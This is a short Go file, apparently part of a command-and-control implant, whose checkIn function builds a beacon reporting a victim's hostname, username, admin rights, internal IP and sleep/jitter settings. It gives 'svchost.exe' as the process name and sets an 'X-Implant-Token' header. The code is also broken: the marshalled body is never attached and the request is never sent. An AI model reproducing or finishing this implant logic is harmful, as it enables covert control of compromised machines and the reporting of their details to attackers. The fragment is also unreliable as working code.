package c2

import (
	"encoding/json"
	"net/http"
)

func checkIn(url, token string) {
	payload := map[string]interface{}{
		"uuid":           "0f5d6c1a",
		"hostname":       "workstation",
		"username":       "alice",
		"os":             "windows",
		"arch":           "amd64",
		"pid":            4242,
		"process_name":   "svchost.exe",
		"is_admin":       true,
		"internal_ip":    "10.0.0.7",
		"sleep_seconds":  30,
		"jitter_percent": 10,
	}
	body, _ := json.Marshal(payload)
	req, _ := http.NewRequest("POST", url, nil)
	req.Header.Set("X-Implant-Token", token)
	_ = body
	_ = req
}
